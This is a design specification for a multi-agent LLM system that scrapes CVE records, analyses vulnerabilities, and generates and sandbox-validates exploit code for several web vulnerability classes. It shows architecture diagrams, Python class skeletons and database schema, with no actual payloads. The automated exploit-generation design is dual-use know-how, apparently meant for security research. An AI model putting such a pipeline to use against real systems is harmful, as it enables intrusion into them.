# Design Specification Document (DSD)

## A Multi-Agent Framework for Automated Exploit Generation

**Date:** December 2025

---

**Authors:**
- Kirollos Zikry
- Mohab Bahnassy
- Janna Osama
- Aly Mahmoud
- Ahmed Elkhodary

**Supervisor:** Prof. Amr El-Mougy
**Industry Partner:** CyShield
**Institution:** Computer Science and Engineering Department

---

## Table of Contents

1. [Introduction](#1-introduction)
2. [System Architecture](#2-system-architecture)
3. [Component Design](#3-component-design)
4. [Data Design](#4-data-design)
5. [Interface Design](#5-interface-design)
6. [Agent Design](#6-agent-design)
7. [Security Design](#7-security-design)
8. [Deployment Design](#8-deployment-design)
9. [Appendices](#9-appendices)

---

## 1. Introduction

### 1.1 Purpose

This Design Specification Document (DSD) provides a comprehensive technical blueprint for the Multi-Agent Framework for Automated Exploit Generation. It describes the system architecture, component interactions, data structures, and implementation details required to build and maintain the system.

### 1.2 Scope

This document covers:
- High-level and detailed system architecture
- Multi-agent design patterns and communication protocols
- Database schema and data flow
- API design and interface specifications
- Security architecture and containerization strategy
- Deployment configurations and infrastructure requirements

### 1.3 Definitions

Refer to SRS Section 1.3 for complete definitions. Additional design-specific terms:

| Term | Definition |
|------|------------|
| Hub-and-Spoke | Architecture pattern where central coordinator routes all communications |
| Consumer Group | Redis Streams feature for distributing messages across workers |
| LRU Cache | Least Recently Used cache eviction policy |
| TTL | Time To Live - cache entry expiration time |
| Pydantic | Python library for data validation using type annotations |
| SQLAlchemy | Python SQL toolkit and ORM |
| FastAPI | Modern Python web framework for building APIs |

### 1.4 References

1. Software Requirements Specification (SRS) - Version 1.0
2. PROJECT_DOCUMENTATION.md - Technical documentation
3. Progress Presentation - December 2025
4. LangChain Documentation
5. LangGraph Documentation
6. FastAPI Documentation
7. Docker SDK for Python Documentation

---

## 2. System Architecture

### 2.1 Architectural Overview

The system follows a layered architecture with a multi-agent core, implemented using the Hub-and-Spoke pattern for agent coordination.

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                           PRESENTATION LAYER                                 │
│   ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐            │
│   │       CLI       │  │    REST API     │  │  Web Dashboard  │            │
│   │  (Click/Typer)  │  │    (FastAPI)    │  │     (HTML/JS)   │            │
│   └─────────────────┘  └─────────────────┘  └─────────────────┘            │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                          ORCHESTRATION LAYER                                 │
│   ┌─────────────────────────────────────────────────────────────────┐      │
│   │                    Orchestrator Agent                            │      │
│   │              (Hub-and-Spoke Coordinator)                         │      │
│   │  • Workflow State Management                                     │      │
│   │  • Agent Task Dispatch                                           │      │
│   │  • Priority Queue Management                                     │      │
│   └─────────────────────────────────────────────────────────────────┘      │
│   ┌─────────────────────────────────────────────────────────────────┐      │
│   │                    Parallel Executor                             │      │
│   │              (Concurrent Workflow Manager)                       │      │
│   └─────────────────────────────────────────────────────────────────┘      │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                             AGENT LAYER                                      │
│   ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌────────────┐ ┌──────────┐│
│   │  Scraper   │ │  Analyzer  │ │ Generator  │ │ Validator  │ │ Reporter ││
│   │   Agent    │ │   Agent    │ │   Agent    │ │   Agent    │ │  Agent   ││
│   └────────────┘ └────────────┘ └────────────┘ └────────────┘ └──────────┘│
│                                       │                                     │
│                    ┌──────────────────┼──────────────────┐                 │
│                    ▼                  ▼                  ▼                 │
│   ┌────────────────────────────────────────────────────────────────┐      │
│   │               Specialized Exploit Agents                        │      │
│   │  ┌──────┐ ┌──────┐ ┌──────┐ ┌──────┐ ┌──────┐ ┌──────┐ ┌────┐│      │
│   │  │ SQLi │ │ XSS  │ │ CMDi │ │ Path │ │ SSRF │ │ Auth │ │Des.││      │
│   │  │Agent │ │Agent │ │Agent │ │Trav. │ │Agent │ │Bypass│ │    ││      │
│   │  └──────┘ └──────┘ └──────┘ └──────┘ └──────┘ └──────┘ └────┘│      │
│   └────────────────────────────────────────────────────────────────┘      │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                          COMMUNICATION LAYER                                 │
│   ┌─────────────────────────────────────────────────────────────────┐      │
│   │                    Redis Streams Message Broker                  │      │
│   │  • Consumer Groups for Load Distribution                        │      │
│   │  • Guaranteed Message Delivery                                  │      │
│   │  • Message Persistence                                          │      │
│   └─────────────────────────────────────────────────────────────────┘      │
│   ┌─────────────────────────────────────────────────────────────────┐      │
│   │                      Agent Registry                              │      │
│   │  • Agent Registration & Discovery                               │      │
│   │  • Capability Advertisement                                      │      │
│   │  • Heartbeat Monitoring                                         │      │
│   └─────────────────────────────────────────────────────────────────┘      │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                           SUPPORT SERVICES                                   │
│   ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐            │
│   │ Learning System │  │ Environment     │  │ Docker Manager  │            │
│   │ • Pattern Lib   │  │ Cache (LRU+TTL) │  │ • Build Images  │            │
│   │ • Feedback Loop │  │ • 50-100x Speed │  │ • Run Containers│            │
│   └─────────────────┘  └─────────────────┘  └─────────────────┘            │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                             DATA LAYER                                       │
│   ┌───────────────────────────────┐  ┌───────────────────────────────┐     │
│   │    PostgreSQL + pgvector      │  │        Redis Cache            │     │
│   │  • Vulnerability Table        │  │  • Session Data               │     │
│   │  • SourceCode Table           │  │  • Query Cache                │     │
│   │  • ExploitAttempt Table       │  │  • Rate Limiting              │     │
│   │  • Report Table               │  │                               │     │
│   │  • AuditLog Table             │  │                               │     │
│   └───────────────────────────────┘  └───────────────────────────────┘     │
└─────────────────────────────────────────────────────────────────────────────┘
                                    │
                                    ▼
┌─────────────────────────────────────────────────────────────────────────────┐
│                         OBSERVABILITY LAYER                                  │
│   ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐            │
│   │   Prometheus    │  │     Grafana     │  │     Jaeger      │            │
│   │  (Metrics)      │  │  (Dashboards)   │  │   (Tracing)     │            │
│   └─────────────────┘  └─────────────────┘  └─────────────────┘            │
│   ┌─────────────────────────────────────────────────────────────────┐      │
│   │              Notification Service (Email/Slack/Teams)            │      │
│   └─────────────────────────────────────────────────────────────────┘      │
└─────────────────────────────────────────────────────────────────────────────┘
```

### 2.2 Design Patterns

#### 2.2.1 Hub-and-Spoke Pattern

The Orchestrator acts as the central hub, coordinating all agent interactions:

```
                          ┌─────────────────┐
                          │   Orchestrator  │
                          │      (Hub)      │
                          └────────┬────────┘
                                   │
         ┌─────────────────────────┼─────────────────────────┐
         │              │          │          │              │
         ▼              ▼          ▼          ▼              ▼
    ┌─────────┐   ┌─────────┐ ┌─────────┐ ┌─────────┐  ┌─────────┐
    │ Scraper │   │Analyzer │ │Generator│ │Validator│  │Reporter │
    │ (Spoke) │   │ (Spoke) │ │ (Spoke) │ │ (Spoke) │  │ (Spoke) │
    └─────────┘   └─────────┘ └─────────┘ └─────────┘  └─────────┘
```

**Benefits:**
- Centralized state management
- Simplified debugging and monitoring
- Clear message routing
- No direct agent-to-agent coupling

#### 2.2.2 Strategy Pattern for Exploit Generation

```python
class ExploitGenerationStrategy(ABC):
    @abstractmethod
    async def generate(self, context: VulnerabilityContext) -> ExploitCode:
        pass

class SQLiStrategy(ExploitGenerationStrategy):
    async def generate(self, context: VulnerabilityContext) -> ExploitCode:
        # SQL injection specific logic
        pass

class XSSStrategy(ExploitGenerationStrategy):
    async def generate(self, context: VulnerabilityContext) -> ExploitCode:
        # XSS specific logic
        pass

class GeneratorAgent:
    def __init__(self):
        self.strategies = {
            "sqli": SQLiStrategy(),
            "xss": XSSStrategy(),
            # ... more strategies
        }

    async def generate(self, vuln_type: str, context: VulnerabilityContext):
        strategy = self.strategies.get(vuln_type, FallbackStrategy())
        return await strategy.generate(context)
```

#### 2.2.3 Observer Pattern for Event Handling

```python
class WorkflowEventPublisher:
    def __init__(self):
        self.subscribers: Dict[str, List[Callable]] = {}

    def subscribe(self, event_type: str, callback: Callable):
        self.subscribers.setdefault(event_type, []).append(callback)

    async def publish(self, event: WorkflowEvent):
        for callback in self.subscribers.get(event.type, []):
            await callback(event)
```

### 2.3 Technology Stack

| Layer | Technology | Justification |
|-------|------------|---------------|
| Language | Python 3.11+ | Modern async support, rich ML ecosystem |
| Web Framework | FastAPI | High performance, automatic OpenAPI docs |
| ORM | SQLAlchemy 2.0 | Async support, type safety |
| Database | PostgreSQL 15 | Robust, pgvector extension |
| Vector Search | pgvector | Native PostgreSQL vector operations |
| Cache/Broker | Redis 7.0 | Streams support, high performance |
| LLM Framework | LangChain/LangGraph | Agent orchestration, tool integration |
| Containerization | Docker | Industry standard, isolation |
| API Docs | OpenAPI/Swagger | Auto-generated, interactive |
| Metrics | Prometheus | Industry standard for monitoring |
| Tracing | OpenTelemetry/Jaeger | Distributed tracing standard |

---

## 3. Component Design

### 3.1 Data Ingestion Module

#### 3.1.1 Component Diagram

```
┌────────────────────────────────────────────────────────────────┐
│                    Data Ingestion Module                        │
│  ┌──────────────────┐  ┌──────────────────┐                    │
│  │   NVD Scraper    │  │  GitHub Scraper  │                    │
│  │  ┌────────────┐  │  │  ┌────────────┐  │                    │
│  │  │ API Client │  │  │  │GraphQL CLI │  │                    │
│  │  └────────────┘  │  │  └────────────┘  │                    │
│  │  ┌────────────┐  │  │  ┌────────────┐  │                    │
│  │  │Rate Limiter│  │  │  │Rate Limiter│  │                    │
│  │  └────────────┘  │  │  └────────────┘  │                    │
│  │  ┌────────────┐  │  │  ┌────────────┐  │                    │
│  │  │Data Parser │  │  │  │Data Parser │  │                    │
│  │  └────────────┘  │  │  └────────────┘  │                    │
│  └──────────────────┘  └──────────────────┘                    │
│                              │                                  │
│                              ▼                                  │
│  ┌────────────────────────────────────────────────────────┐    │
│  │                   Reference Scraper                     │    │
│  │  • URL Fetcher  • Content Parser  • Code Extractor     │    │
│  └────────────────────────────────────────────────────────┘    │
│                              │                                  │
│                              ▼                                  │
│  ┌────────────────────────────────────────────────────────┐    │
│  │                    Data Merger                          │    │
│  │  • Deduplication  • Conflict Resolution  • Enrichment  │    │
│  └────────────────────────────────────────────────────────┘    │
│                              │                                  │
│                              ▼                                  │
│  ┌────────────────────────────────────────────────────────┐    │
│  │                 Embedding Generator                     │    │
│  │           (OpenAI text-embedding-ada-002)              │    │
│  └────────────────────────────────────────────────────────┘    │
└────────────────────────────────────────────────────────────────┘
```

#### 3.1.2 Class Design

```python
# src/data_ingestion/scrapers/nvd_scraper.py

class NVDScraper:
    """Scrapes vulnerability data from NVD API 2.0"""

    def __init__(
        self,
        api_key: Optional[str] = None,
        rate_limit: float = 0.6,  # requests per second
    ):
        self.api_key = api_key
        self.rate_limiter = RateLimiter(rate_limit)
        self.client = AsyncHTTPClient()

    async def fetch_cve(self, cve_id: str) -> NVDResponse:
        """Fetch single CVE data"""
        await self.rate_limiter.acquire()
        response = await self.client.get(
            f"{NVD_BASE_URL}/cves/2.0",
            params={"cveId": cve_id},
            headers=self._get_headers()
        )
        return NVDResponse.parse(response.json())

    async def search_cves(
        self,
        keyword: Optional[str] = None,
        cwe_id: Optional[str] = None,
        start_date: Optional[datetime] = None,
        end_date: Optional[datetime] = None,
    ) -> List[NVDResponse]:
        """Search CVEs with filters"""
        pass

    def _get_headers(self) -> Dict[str, str]:
        headers = {"Accept": "application/json"}
        if self.api_key:
            headers["apiKey"] = self.api_key
        return headers
```

```python
# src/data_ingestion/scrapers/github_scraper.py

class GitHubSecurityScraper:
    """Scrapes security advisories from GitHub GraphQL API"""

    GRAPHQL_QUERY = """
    query($cve: String!) {
        securityAdvisories(identifier: {type: CVE, value: $cve}) {
            nodes {
                ghsaId
                summary
                description
                severity
                vulnerabilities(first: 10) {
                    nodes {
                        package { name ecosystem }
                        vulnerableVersionRange
                        firstPatchedVersion { identifier }
                    }
                }
            }
        }
    }
    """

    async def fetch_advisory(self, cve_id: str) -> GitHubAdvisory:
        """Fetch security advisory for CVE"""
        pass
```

### 3.2 Orchestration Module

#### 3.2.1 State Machine Design

```python
from enum import Enum
from transitions import Machine

class WorkflowState(Enum):
    IDLE = "idle"
    SCRAPING = "scraping"
    ANALYZING = "analyzing"
    GENERATING = "generating"
    VALIDATING = "validating"
    REPORTING = "reporting"
    COMPLETED = "completed"
    FAILED = "failed"

class WorkflowStateMachine:
    states = [s.value for s in WorkflowState]

    transitions = [
        {'trigger': 'start', 'source': 'idle', 'dest': 'scraping'},
        {'trigger': 'scrape_complete', 'source': 'scraping', 'dest': 'analyzing'},
        {'trigger': 'analyze_complete', 'source': 'analyzing', 'dest': 'generating'},
        {'trigger': 'generate_complete', 'source': 'generating', 'dest': 'validating'},
        {'trigger': 'validate_success', 'source': 'validating', 'dest': 'reporting'},
        {'trigger': 'validate_retry', 'source': 'validating', 'dest': 'generating'},
        {'trigger': 'report_complete', 'source': 'reporting', 'dest': 'completed'},
        {'trigger': 'fail', 'source': '*', 'dest': 'failed'},
    ]

    def __init__(self, workflow_id: str):
        self.workflow_id = workflow_id
        self.machine = Machine(
            model=self,
            states=self.states,
            transitions=self.transitions,
            initial='idle'
        )
```

#### 3.2.2 Orchestrator Class Design

```python
# src/orchestration/orchestrator.py

class Orchestrator:
    """Central coordinator for the multi-agent pipeline"""

    def __init__(
        self,
        message_broker: MessageBroker,
        agent_registry: AgentRegistry,
        db_session: AsyncSession,
    ):
        self.broker = message_broker
        self.registry = agent_registry
        self.db = db_session
        self.active_workflows: Dict[str, WorkflowStateMachine] = {}

    async def submit_workflow(
        self,
        cve_id: str,
        priority: Priority = Priority.NORMAL,
        options: Optional[WorkflowOptions] = None,
    ) -> str:
        """Submit a new workflow for processing"""
        workflow_id = str(uuid.uuid4())

        # Create state machine
        state_machine = WorkflowStateMachine(workflow_id)
        self.active_workflows[workflow_id] = state_machine

        # Persist workflow
        await self._persist_workflow(workflow_id, cve_id, priority)

        # Start pipeline
        state_machine.start()
        await self._dispatch_scraping(workflow_id, cve_id)

        return workflow_id

    async def _dispatch_scraping(self, workflow_id: str, cve_id: str):
        """Dispatch scraping task to Scraper Agent"""
        message = AgentMessage(
            type=MessageType.SCRAPE_CVE,
            workflow_id=workflow_id,
            payload={"cve_id": cve_id},
        )
        await self.broker.publish("scraper_tasks", message)

    async def handle_agent_response(self, response: AgentResponse):
        """Handle response from agent and transition workflow"""
        workflow = self.active_workflows.get(response.workflow_id)
        if not workflow:
            raise WorkflowNotFoundError(response.workflow_id)

        if response.status == ResponseStatus.SUCCESS:
            await self._transition_to_next_stage(workflow, response)
        else:
            await self._handle_failure(workflow, response)
```

#### 3.2.3 Parallel Executor Design

```python
# src/orchestration/parallel_executor.py

class ParallelExecutor:
    """Manages concurrent workflow execution with priority queue"""

    def __init__(
        self,
        max_workers: int = 5,
        orchestrator: Orchestrator,
    ):
        self.max_workers = max_workers
        self.orchestrator = orchestrator
        self.queue: PriorityQueue[WorkflowTask] = PriorityQueue()
        self.active_tasks: Dict[str, asyncio.Task] = {}
        self.semaphore = asyncio.Semaphore(max_workers)

    async def submit(
        self,
        cve_id: str,
        priority: Priority = Priority.NORMAL,
    ) -> str:
        """Submit workflow to execution queue"""
        task = WorkflowTask(cve_id=cve_id, priority=priority)
        await self.queue.put((priority.value, task))
        return task.id

    async def run(self):
        """Main execution loop"""
        while True:
            _, task = await self.queue.get()
            async with self.semaphore:
                asyncio_task = asyncio.create_task(
                    self._execute_workflow(task)
                )
                self.active_tasks[task.id] = asyncio_task

    async def _execute_workflow(self, task: WorkflowTask):
        """Execute single workflow"""
        try:
            workflow_id = await self.orchestrator.submit_workflow(
                task.cve_id,
                task.priority,
            )
            await self.orchestrator.wait_for_completion(workflow_id)
        finally:
            del self.active_tasks[task.id]
```

### 3.3 Agent Module

#### 3.3.1 Base Agent Interface

```python
# src/agents/base_agent.py

from abc import ABC, abstractmethod
from pydantic import BaseModel

class AgentCapabilities(BaseModel):
    """Declares agent capabilities for registry"""
    agent_type: str
    supported_message_types: List[MessageType]
    supported_vuln_types: Optional[List[str]] = None
    max_concurrent_tasks: int = 1

class BaseAgent(ABC):
    """Abstract base class for all agents"""

    def __init__(
        self,
        agent_id: str,
        message_broker: MessageBroker,
        db_session: AsyncSession,
    ):
        self.agent_id = agent_id
        self.broker = message_broker
        self.db = db_session
        self.capabilities = self._define_capabilities()

    @abstractmethod
    def _define_capabilities(self) -> AgentCapabilities:
        """Define agent capabilities"""
        pass

    @abstractmethod
    async def process_message(self, message: AgentMessage) -> AgentResponse:
        """Process incoming message"""
        pass

    async def start(self):
        """Start agent message processing loop"""
        await self._register()
        await self._start_heartbeat()
        await self._consume_messages()

    async def _register(self):
        """Register with agent registry"""
        await self.broker.publish(
            "agent_registry",
            RegistrationMessage(
                agent_id=self.agent_id,
                capabilities=self.capabilities,
            )
        )
```

#### 3.3.2 Scraper Agent Design

```python
# src/agents/scraper_agent.py

class ScraperAgent(BaseAgent):
    """Agent responsible for CVE data collection"""

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.nvd_scraper = NVDScraper()
        self.github_scraper = GitHubSecurityScraper()
        self.reference_scraper = ReferenceScraper()

    def _define_capabilities(self) -> AgentCapabilities:
        return AgentCapabilities(
            agent_type="scraper",
            supported_message_types=[MessageType.SCRAPE_CVE],
            max_concurrent_tasks=3,
        )

    async def process_message(self, message: AgentMessage) -> AgentResponse:
        if message.type == MessageType.SCRAPE_CVE:
            return await self._handle_scrape_cve(message)
        raise UnsupportedMessageTypeError(message.type)

    async def _handle_scrape_cve(self, message: AgentMessage) -> AgentResponse:
        cve_id = message.payload["cve_id"]

        # Fetch from multiple sources concurrently
        nvd_data, github_data = await asyncio.gather(
            self.nvd_scraper.fetch_cve(cve_id),
            self.github_scraper.fetch_advisory(cve_id),
            return_exceptions=True,
        )

        # Fetch references if available
        references = await self._fetch_references(nvd_data)

        # Merge and store data
        vulnerability = await self._merge_and_store(
            cve_id, nvd_data, github_data, references
        )

        # Generate embedding
        await self._generate_embedding(vulnerability)

        return AgentResponse(
            workflow_id=message.workflow_id,
            status=ResponseStatus.SUCCESS,
            payload={"vulnerability_id": vulnerability.id},
        )
```

#### 3.3.3 Analyzer Agent Design

```python
# src/agents/analyzer_agent.py

class AnalyzerAgent(BaseAgent):
    """LLM-powered vulnerability analysis agent"""

    def __init__(self, *args, llm_provider: str = "openai", **kwargs):
        super().__init__(*args, **kwargs)
        self.llm = self._init_llm(llm_provider)
        self.analysis_chain = self._build_analysis_chain()

    def _init_llm(self, provider: str) -> BaseLLM:
        if provider == "openai":
            return ChatOpenAI(model="gpt-4", temperature=0)
        elif provider == "anthropic":
            return ChatAnthropic(model="claude-3-opus")
        raise ValueError(f"Unknown provider: {provider}")

    def _build_analysis_chain(self) -> LLMChain:
        prompt = PromptTemplate(
            input_variables=["cve_id", "description", "cwe", "cvss"],
            template=ANALYSIS_PROMPT_TEMPLATE,
        )
        return LLMChain(llm=self.llm, prompt=prompt)

    async def process_message(self, message: AgentMessage) -> AgentResponse:
        vulnerability = await self._fetch_vulnerability(
            message.payload["vulnerability_id"]
        )

        # Run LLM analysis
        analysis_result = await self.analysis_chain.arun(
            cve_id=vulnerability.cve_id,
            description=vulnerability.description,
            cwe=vulnerability.cwe_id,
            cvss=vulnerability.cvss_score,
        )

        # Parse structured output
        analysis = self._parse_analysis(analysis_result)

        # Store analysis
        await self._store_analysis(vulnerability.id, analysis)

        return AgentResponse(
            workflow_id=message.workflow_id,
            status=ResponseStatus.SUCCESS,
            payload={
                "vulnerability_type": analysis.vulnerability_type,
                "attack_vectors": analysis.attack_vectors,
                "entry_points": analysis.entry_points,
                "exploitation_likelihood": analysis.exploitation_likelihood,
            },
        )
```

#### 3.3.4 Generator Agent Design

```python
# src/agents/generator_agent.py

class GeneratorAgent(BaseAgent):
    """Exploit code generation agent with specialized sub-agents"""

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.specialized_agents: Dict[str, SpecializedExploitAgent] = {
            "sqli": SQLiAgent(),
            "xss": XSSAgent(),
            "cmdi": CommandInjectionAgent(),
            "path_traversal": PathTraversalAgent(),
            "ssrf": SSRFAgent(),
            "auth_bypass": AuthBypassAgent(),
            "deserialization": DeserializationAgent(),
        }
        self.fallback_agent = GenericExploitAgent()

    async def process_message(self, message: AgentMessage) -> AgentResponse:
        vuln_type = message.payload["vulnerability_type"].lower()
        context = VulnerabilityContext.from_payload(message.payload)

        # Select appropriate specialized agent
        agent = self.specialized_agents.get(vuln_type, self.fallback_agent)

        # Generate exploit
        exploit = await agent.generate(context)

        # Validate syntax
        if not await self._validate_syntax(exploit):
            return AgentResponse(
                workflow_id=message.workflow_id,
                status=ResponseStatus.FAILURE,
                error="Generated code has syntax errors",
            )

        # Store exploit attempt
        attempt_id = await self._store_attempt(
            message.workflow_id,
            message.payload["cve_id"],
            exploit,
        )

        return AgentResponse(
            workflow_id=message.workflow_id,
            status=ResponseStatus.SUCCESS,
            payload={
                "attempt_id": attempt_id,
                "exploit_code": exploit.code,
                "exploit_language": exploit.language,
            },
        )
```

#### 3.3.5 Validator Agent Design

```python
# src/agents/validator_agent.py

class ValidatorAgent(BaseAgent):
    """Sandbox-based exploit validation agent"""

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.environment_builder = EnvironmentBuilder()
        self.docker_manager = DockerManager()
        self.environment_cache = EnvironmentCache(
            max_size=100,
            ttl=3600,
        )

    async def process_message(self, message: AgentMessage) -> AgentResponse:
        exploit_code = message.payload["exploit_code"]
        vuln_type = message.payload["vulnerability_type"]

        # Get or build environment
        environment = await self._get_environment(vuln_type)

        # Execute exploit in sandbox
        result = await self._execute_in_sandbox(
            environment,
            exploit_code,
            timeout=300,
        )

        # Analyze results
        success = self._check_success_indicators(result)

        # Store validation result
        await self._store_result(
            message.payload["attempt_id"],
            result,
            success,
        )

        return AgentResponse(
            workflow_id=message.workflow_id,
            status=ResponseStatus.SUCCESS if success else ResponseStatus.VALIDATION_FAILED,
            payload={
                "validation_success": success,
                "execution_logs": result.logs,
                "evidence": result.evidence if success else None,
                "error_analysis": result.error_analysis if not success else None,
            },
        )

    async def _execute_in_sandbox(
        self,
        environment: DockerEnvironment,
        exploit_code: str,
        timeout: int,
    ) -> ExecutionResult:
        """Execute exploit in isolated Docker container"""
        container = await self.docker_manager.create_container(
            image=environment.image,
            network_mode="none",  # Network isolation
            mem_limit="512m",
            cpu_quota=50000,
            read_only=True,
            user="nobody",
        )

        try:
            # Copy exploit to container
            await self.docker_manager.copy_to_container(
                container,
                exploit_code,
                "/tmp/exploit.py",
            )

            # Execute with timeout
            exit_code, stdout, stderr = await asyncio.wait_for(
                self.docker_manager.exec_run(
                    container,
                    ["python", "/tmp/exploit.py"],
                ),
                timeout=timeout,
            )

            return ExecutionResult(
                exit_code=exit_code,
                stdout=stdout,
                stderr=stderr,
                logs=await self.docker_manager.logs(container),
            )
        finally:
            # Cleanup
            await asyncio.sleep(10)  # Allow evidence collection
            await self.docker_manager.remove_container(container)
```

### 3.4 Communication Module

#### 3.4.1 Message Broker Design

```python
# src/communication/message_broker.py

class RedisStreamsBroker(MessageBroker):
    """Redis Streams-based message broker with consumer groups"""

    def __init__(
        self,
        redis_url: str,
        consumer_group: str,
        consumer_name: str,
    ):
        self.redis = Redis.from_url(redis_url)
        self.consumer_group = consumer_group
        self.consumer_name = consumer_name

    async def publish(self, stream: str, message: AgentMessage):
        """Publish message to stream"""
        await self.redis.xadd(
            stream,
            {"data": message.json()},
            maxlen=10000,  # Keep last 10k messages
        )

    async def subscribe(
        self,
        stream: str,
        callback: Callable[[AgentMessage], Awaitable[None]],
    ):
        """Subscribe to stream with consumer group"""
        # Create consumer group if not exists
        try:
            await self.redis.xgroup_create(
                stream,
                self.consumer_group,
                mkstream=True,
            )
        except ResponseError:
            pass  # Group already exists

        while True:
            messages = await self.redis.xreadgroup(
                self.consumer_group,
                self.consumer_name,
                {stream: ">"},
                count=10,
                block=5000,
            )

            for _, message_list in messages:
                for message_id, data in message_list:
                    try:
                        msg = AgentMessage.parse_raw(data[b"data"])
                        await callback(msg)
                        await self.redis.xack(
                            stream,
                            self.consumer_group,
                            message_id,
                        )
                    except Exception as e:
                        await self._handle_error(message_id, e)
```

#### 3.4.2 Message Protocol

```python
# src/communication/protocol.py

class MessageType(str, Enum):
    # Scraper messages
    SCRAPE_CVE = "scrape_cve"
    SCRAPE_REFERENCES = "scrape_references"

    # Analyzer messages
    ANALYZE_VULNERABILITY = "analyze_vulnerability"

    # Generator messages
    GENERATE_EXPLOIT = "generate_exploit"
    REFINE_EXPLOIT = "refine_exploit"

    # Validator messages
    VALIDATE_EXPLOIT = "validate_exploit"
    BUILD_ENVIRONMENT = "build_environment"

    # Reporter messages
    GENERATE_REPORT = "generate_report"

    # Control messages
    CANCEL_WORKFLOW = "cancel_workflow"
    HEARTBEAT = "heartbeat"

class AgentMessage(BaseModel):
    """Standard message format for inter-agent communication"""

    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    type: MessageType
    workflow_id: str
    source_agent: Optional[str] = None
    target_agent: Optional[str] = None
    payload: Dict[str, Any]
    metadata: Dict[str, Any] = Field(default_factory=dict)
    timestamp: datetime = Field(default_factory=datetime.utcnow)
    correlation_id: Optional[str] = None

    class Config:
        use_enum_values = True

class AgentResponse(BaseModel):
    """Standard response format from agents"""

    workflow_id: str
    status: ResponseStatus
    payload: Dict[str, Any] = Field(default_factory=dict)
    error: Optional[str] = None
    execution_time_ms: Optional[float] = None
    timestamp: datetime = Field(default_factory=datetime.utcnow)
```

---

## 4. Data Design

### 4.1 Entity-Relationship Diagram

```
┌─────────────────────┐       ┌─────────────────────┐
│    Vulnerability    │       │     SourceCode      │
├─────────────────────┤       ├─────────────────────┤
│ PK id               │       │ PK id               │
│    cve_id (unique)  │◄──────│ FK cve_id           │
│    summary          │       │    repository_url   │
│    description      │       │    commit_hash      │
│    description_emb  │       │    file_path        │
│    vulnerability_   │       │    language         │
│      type           │       │    source_code      │
│    cwe_id           │       │    vulnerable_      │
│    cwe_name         │       │      function       │
│    cvss_version     │       │    line_number      │
│    cvss_score       │       │    code_snippet     │
│    cvss_vector      │       │    is_patched       │
│    severity         │       │    patch_diff       │
│    affected_product │       │    created_at       │
│    affected_vendor  │       │    updated_at       │
│    affected_versions│       └─────────────────────┘
│    references       │
│    published_date   │
│    exploitation_    │       ┌─────────────────────┐
│      status         │       │   ExploitAttempt    │
│    created_at       │       ├─────────────────────┤
│    updated_at       │       │ PK id               │
└─────────────────────┘       │ FK cve_id           │◄──┐
          │                   │    attempt_number   │   │
          │                   │    exploit_code     │   │
          │                   │    exploit_language │   │
          └──────────────────►│    exploit_type     │   │
                              │    generated_by_    │   │
                              │      agent          │   │
                              │    llm_provider     │   │
                              │    llm_model        │   │
                              │    validation_      │   │
                              │      status         │   │
                              │    validation_      │   │
                              │      evidence       │   │
                              │    validation_logs  │   │
                              │    is_successful    │   │
                              │    container_id     │   │
                              │    execution_time   │   │
                              │    created_at       │   │
                              │    updated_at       │   │
                              └─────────────────────┘   │
                                                        │
┌─────────────────────┐       ┌─────────────────────┐   │
│       Report        │       │      AuditLog       │   │
├─────────────────────┤       ├─────────────────────┤   │
│ PK id               │       │ PK id               │   │
│ FK cve_id           │       │ FK cve_id           │   │
│ FK successful_      │       │    event_type       │   │
│    exploit_attempt_ │───────│    event_category   │   │
│    id               │       │    event_           │   │
│    report_type      │       │      description    │   │
│    title            │       │    agent_id         │   │
│    executive_       │       │    event_data       │   │
│      summary        │       │    severity         │   │
│    vulnerability_   │       │    success          │   │
│      details        │       │    error_message    │   │
│    exploit_         │       │    timestamp        │   │
│      documentation  │       └─────────────────────┘   │
│    validation_      │                                 │
│      evidence       │                                 │
│    remediation_     │                                 │
│      guidance       │                                 │
│    file_path        │                                 │
│    file_size_bytes  │                                 │
│    generated_at     │                                 │
│    created_at       │                                 │
│    updated_at       │                                 │
└─────────────────────┘                                 │
          │                                             │
          └─────────────────────────────────────────────┘
```

### 4.2 Database Indexes

```sql
-- Vulnerability indexes
CREATE INDEX idx_vulnerability_cve_id ON vulnerabilities(cve_id);
CREATE INDEX idx_vulnerability_type ON vulnerabilities(vulnerability_type);
CREATE INDEX idx_vulnerability_severity ON vulnerabilities(severity);
CREATE INDEX idx_vulnerability_cvss ON vulnerabilities(cvss_score);
CREATE INDEX idx_vulnerability_published ON vulnerabilities(published_date);
CREATE INDEX idx_vulnerability_type_severity ON vulnerabilities(vulnerability_type, severity);

-- Vector similarity index (IVFFlat for pgvector)
CREATE INDEX idx_vulnerability_embedding ON vulnerabilities
    USING ivfflat (description_embedding vector_cosine_ops)
    WITH (lists = 100);

-- SourceCode indexes
CREATE INDEX idx_source_code_cve ON source_code(cve_id);
CREATE INDEX idx_source_code_file ON source_code(file_path);
CREATE INDEX idx_source_code_cve_file ON source_code(cve_id, file_path);

-- ExploitAttempt indexes
CREATE INDEX idx_exploit_attempts_cve ON exploit_attempts(cve_id);
CREATE INDEX idx_exploit_attempts_status ON exploit_attempts(validation_status);
CREATE INDEX idx_exploit_attempts_cve_status ON exploit_attempts(cve_id, validation_status);

-- AuditLog indexes
CREATE INDEX idx_audit_logs_type ON audit_logs(event_type);
CREATE INDEX idx_audit_logs_category ON audit_logs(event_category);
CREATE INDEX idx_audit_logs_timestamp ON audit_logs(timestamp);
CREATE INDEX idx_audit_logs_cve ON audit_logs(cve_id);
